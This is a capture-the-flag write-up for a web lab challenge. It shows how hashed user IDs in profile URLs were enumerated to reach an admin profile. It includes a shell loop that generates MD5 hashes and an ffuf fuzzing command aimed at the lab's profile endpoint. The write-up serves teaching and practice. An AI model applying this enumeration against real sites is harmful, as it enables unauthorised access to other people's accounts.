---
title: "CyLab: Hashgate"
date: 2026-11-22T14:57:53+01:00
draft: false
summary: "You have gotten access to an organisation's portal. Submit your email and password, and it redirects you to your profile. But be careful: just because access to the admin isn’t directly exposed doesn’t mean it’s secure. Maybe someone forgot that obscurity isn’t security... Can you find your way into the admin’s profile for this organisation and capture the flag?"
# Platform / event, e.g. HackTheBox, TryHackMe, picoCTF
categories: ["CyLab security Academy"]
# Techniques and tools, e.g. web, sqli, privesc, reversing, ghidra
tags: ["CyLab", "Web Exploitation", "Medium", "Insecure Direct Object Reference", "Information Disclosure"]
---

## Overview

- **Platform:** CyLab Security Academy 
- **Category:** Web Exploitation
- **Difficulty:** Medium

### Description
You have gotten access to an organisation's portal. Submit your email and password, and it redirects you to your profile. But be careful: just because access to the admin isn’t directly exposed doesn’t mean it’s secure. Maybe someone forgot that obscurity isn’t security... Can you find your way into the admin’s profile for this organisation and capture the flag?


## Solution

### Finding the credentials
The site is a login form with no registration. I attemped basic SQLi with no luck. The page source contained a valid set of credentials:
```text
<!-- Email: guest@cylabacademy.org Password: guest -->
```
After logging in as the guest, I saw the following message:
```text
Access level: Guest (ID: 3000). Insufficient privileges to view classified data.
```

### Cracking the hash
The URL looks interesting:
```text
http://chatelaine.cylabacademy.net:48257/profile/user/e93028bdc1aacdfb3687181f2031765d
```
The 32 character string in the URL is a MD5 hash. I uploaded it to [CrackStation](https://crackstation.net), which cracked it immediately:
![alt text](image-1.png)
So the profile identifier is just the MD5 of the user's ID.

### Fuzzing for the admin
Rather than guessing what numeric ID the admin has, I generated a wordlist of MD5 hashes for 1-10000:
```text
for i in $(seq 1 10000); do echo -n "$i" | md5sum | cut -d' ' -f1; done > md5.txt
```
Then I fuzzed the endpoint with ``ffuf``:
```text
ffuf -w md5.txt -u http://chatelaine.cylabacademy.net:48257/profile/user/FUZZ
```
![alt text](image-2.png)
This resulted in two hits. The MD5 hash for ``3000`` (the guest) and ``3016`` (admin). Visiting ``/profile/user/53a1320cb5d2f56130ad5222f93da374`` gives me the admin's profile and the flag.
![alt text](image.png)